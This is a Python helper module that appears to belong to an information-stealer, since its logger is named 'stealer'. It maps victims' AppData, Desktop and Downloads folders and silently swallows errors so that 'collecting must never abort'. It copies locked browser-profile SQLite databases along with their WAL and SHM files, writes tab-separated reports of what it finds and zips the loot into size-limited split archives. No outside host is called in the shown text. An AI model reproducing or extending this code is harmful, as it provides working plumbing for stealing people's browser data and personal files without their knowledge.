"""Path helpers, safe file operations, logging and archiving."""

import fnmatch
import logging
import os
import shutil
import sqlite3
import tempfile
import zipfile
from pathlib import Path

IS_WIN = os.name == "nt"
IS_MAC = hasattr(os, "uname") and os.uname().sysname == "Darwin"

log = logging.getLogger("stealer")


# --------------------------------------------------------------------------
# paths
# --------------------------------------------------------------------------
def _env(var, fallback):
    return Path(os.environ.get(var) or fallback).expanduser()


HOME = Path.home()
APPDATA = _env("APPDATA", HOME / "AppData/Roaming")
LOCALAPPDATA = _env("LOCALAPPDATA", HOME / "AppData/Local")
PROGRAMDATA = _env("PROGRAMDATA", "C:/ProgramData")
TEMP = Path(tempfile.gettempdir())

if IS_WIN:
    DESKTOP = HOME / "Desktop"
    DOCUMENTS = HOME / "Documents"
    DOWNLOADS = HOME / "Downloads"
else:
    DESKTOP = HOME / "Desktop"
    DOCUMENTS = HOME / "Documents"
    DOWNLOADS = HOME / "Downloads"


def short(p, limit=70):
    """Human readable relative-ish path for log lines."""
    s = str(p)
    return s if len(s) <= limit else "..." + s[-limit:]


# --------------------------------------------------------------------------
# safe operations
# --------------------------------------------------------------------------
def safe(fn_, *args, label=None, **kwargs):
    """Run fn_, swallow and log failures. Returns None on error."""
    try:
        return fn_(*args, **kwargs)
    except Exception as exc:  # noqa: BLE001 - collecting must never abort
        log.debug("%s failed: %r", label or getattr(fn_, "__name__", "?"), exc)
        return None


def copy_file(src, dst, max_bytes=None):
    """Copy a single file, creating parents. Returns bytes copied or 0."""
    src, dst = Path(src), Path(dst)
    if not src.is_file():
        return 0
    size = src.stat().st_size
    if max_bytes and size > max_bytes:
        return 0
    dst.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src, dst)
    return size


def copy_tree(src, dst, include=None, exclude=None, max_bytes=None, max_total=None):
    """Recursively copy src -> dst honouring glob filters and size caps."""
    src, dst = Path(src), Path(dst)
    if not src.is_dir():
        return 0
    total = 0
    stop = False
    for root, dirs, files in os.walk(src):
        if stop:
            break
        dirs[:] = [d for d in dirs if not matches(d, exclude)]
        rel = Path(root).relative_to(src)
        for name in files:
            path = Path(root) / name
            if include and not matches(name, include):
                continue
            if matches(name, exclude):
                continue
            try:
                size = path.stat().st_size
            except OSError:
                continue
            if max_bytes and size > max_bytes:
                continue
            if max_total and total + size > max_total:
                stop = True
                break
            if copy_file(path, dst / rel / name):
                total += size
    return total


def matches(name, patterns):
    return bool(patterns) and any(fnmatch.fnmatch(name.lower(), p.lower()) for p in patterns)


def copy_sqlite(src, dst):
    """Copy a live SQLite database (plus WAL/SHM) out of a locked profile."""
    src, dst = Path(src), Path(dst)
    if not src.is_file():
        return False
    dst.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src, dst)
    for suffix in ("-wal", "-shm"):
        if src.with_name(src.name + suffix).is_file():
            shutil.copy2(src.with_name(src.name + suffix), dst.with_name(dst.name + suffix))
    return True


def open_sqlite(path):
    """Open a copied database read-only-ish and tolerant of corruption."""
    conn = sqlite3.connect(f"file:{path}?mode=ro", uri=True, timeout=3)
    conn.text_factory = lambda b: b.decode("utf-8", "replace")
    return conn


def query(db, sql, params=()):
    try:
        with open_sqlite(db) as conn:
            yield from conn.execute(sql, params).fetchall()
    except Exception as exc:  # noqa: BLE001
        log.debug("query %s: %r", sql[:40], exc)


# --------------------------------------------------------------------------
# reporting
# --------------------------------------------------------------------------
def append_report(out_dir, name, header, rows):
    """Append tab separated rows to out_dir/name. Skips empty results."""
    rows = list(rows)
    if not rows:
        return 0
    path = Path(out_dir) / name
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8", errors="replace") as fh:
        if header:
            fh.write(f"# {header}\n")
        for row in rows:
            fh.write("\t".join("" if c is None else str(c) for c in row) + "\n")
    return len(rows)


# --------------------------------------------------------------------------
# archiving
# --------------------------------------------------------------------------
_ARCHIVE_SKIP = {"desktop.ini", "Thumbs.db"}


def zip_dir(src, dest_stem, part_bytes=None):
    """Zip src. Returns list of created archive paths (possibly split)."""
    src, dest_stem = Path(src), Path(dest_stem)
    files = [
        p for p in src.rglob("*")
        if p.is_file() and p.name not in _ARCHIVE_SKIP
    ]
    if not files:
        out = dest_stem.with_name(f"{dest_stem.name}.zip")
        with zipfile.ZipFile(out, "w") as zf:
            zf.writestr("empty.txt", "no data collected\n")
        return [out]
    if part_bytes is None:
        out = dest_stem.with_suffix(".zip")
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
            for p in files:
                zf.write(p, p.relative_to(src))
        return [out]

    parts, current, current_size, index = [], None, 0, 0
    for p in files:
        size = p.stat().st_size
        if current is None or (current_size + size > part_bytes and current_size > 0):
            if current is not None:
                current.close()
            index += 1
            out = dest_stem.with_name(f"{dest_stem.name}.part{index:03d}.zip")
            current = zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED)
            current_size = 0
            parts.append(out)
        current.write(p, p.relative_to(src))
        current_size += size
    if current is not None:
        current.close()
    return parts
